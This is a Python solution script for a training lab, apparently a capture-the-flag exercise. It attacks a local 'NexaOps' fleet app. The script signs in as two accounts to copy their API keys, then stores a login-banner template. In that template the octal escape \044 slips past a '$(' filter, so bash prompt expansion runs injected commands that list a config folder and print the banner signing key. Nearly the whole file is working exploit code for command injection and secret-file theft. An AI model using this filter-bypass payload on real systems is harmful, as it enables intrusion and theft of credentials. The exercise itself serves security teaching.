#!/usr/bin/env python3
"""Lab 44 solution: a login banner that bash expands.

    python3 solve.py [--url http://127.0.0.1:8480]

Signs in as marcus.chen and as the administrator dana.whitfield and copies both API keys from My account, follows
the banner preview's Link header to the site's template, stores a template whose \\044 escape bash's prompt
expansion turns into "$", and reads the banner signing key from the next preview. Standard library only.
"""
from __future__ import annotations

import argparse
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

PASSWORD = os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026")
CSRF = re.compile(r'name="csrf-token" content="([^"]+)"|name="csrf_token"\s+value="([^"]+)"'
                  r'|value="([^"]+)"\s+name="csrf_token"')
HOST = "app-01"


def fail(message: str) -> None:
    print(f"[-] {message}")
    sys.exit(1)


def api_key(base: str, username: str) -> str:
    """Sign in through the login page like a browser and copy the API key from My account."""
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    page = opener.open(f"{base}/login", timeout=30).read().decode()
    token = next(g for g in CSRF.search(page).groups() if g)
    form = urllib.parse.urlencode({"username": username, "password": PASSWORD, "csrf_token": token}).encode()
    opener.open(f"{base}/login", data=form, timeout=30)
    match = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', opener.open(f"{base}/account", timeout=30).read().decode())
    if not match:
        fail(f"could not sign in as {username}")
    return match.group(1)


def call(method: str, url: str, key: str, payload: dict | None = None):
    body = json.dumps(payload).encode() if payload is not None else None
    request = urllib.request.Request(url, data=body, method=method, headers={"Authorization": f"Bearer {key}"})
    if body is not None:
        request.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(request, timeout=60) as response:
            return response.status, response.headers, json.loads(response.read() or b"{}")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.headers, json.loads(exc.read() or b"{}")


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL")
    base = parser.parse_args().url.rstrip("/")
    operator = api_key(base, "marcus.chen")
    print("[+] API key of marcus.chen copied from My account")

    # 1. The documented preview, and the way in: its Link header names the site's template.
    preview_url = f"{base}/api/v2/fleet/hosts/{HOST}/banner"
    status, headers, preview = call("GET", preview_url, operator)
    if status != 200:
        fail(f"preview failed: {status}")
    link = re.search(r'<([^>]+)>;\s*rel="template"', headers.get("Link") or "")
    if not link:
        fail("no template link on the preview")
    template_url = base + link.group(1)
    print(f"[+] {HOST} shows {preview['lines'][0]!r}; template: {link.group(1)}")

    # 2. The template is written with PS1 escapes, and only administrators may change it.
    status, _, template = call("GET", template_url, operator)
    original = template["template"]
    print(f"[+] template {original!r}, editable by {template['editableBy']}")
    status, _, refused = call("PUT", template_url, operator, {"template": original})
    print(f"[+] as the operator: {status} {refused.get('error', {}).get('message')}")

    # 3. The administrator's key, from the administrator's own My account page.
    admin = api_key(base, "dana.whitfield")
    print("[+] API key of dana.whitfield copied from My account")

    def banner_with(template_text: str) -> list[str]:
        # 4. Store the template as the administrator, 5. preview it.
        status, _, stored = call("PUT", template_url, admin, {"template": template_text})
        if status != 200:
            fail(f"template refused ({status}): {stored.get('error', {}).get('message')}")
        status, _, shown = call("GET", preview_url, operator)
        if status != 200:
            fail(f"preview failed: {status}")
        return shown["lines"]

    # "$(" is refused, but prompt expansion decodes the octal escape \044 into "$" before it expands.
    listing = " ".join(banner_with(r"\044(ls conf)"))
    print(f"[+] conf holds: {listing}")
    key_file = next((name for name in listing.split() if name.endswith(".key")), None)
    if key_file is None:
        fail("no key file in conf")
    lines = banner_with(rf"\044(cat conf/{key_file})")
    secret = next((m.group(0) for line in lines for m in [re.search(r"lbk-[0-9a-f]{24}", line)] if m), None)
    call("PUT", template_url, admin, {"template": original})      # leave the site's banner as it was
    if secret is None:
        fail(f"no key in the banner: {lines}")
    print(f"[+] banner signing key: {secret}")


if __name__ == "__main__":
    main()
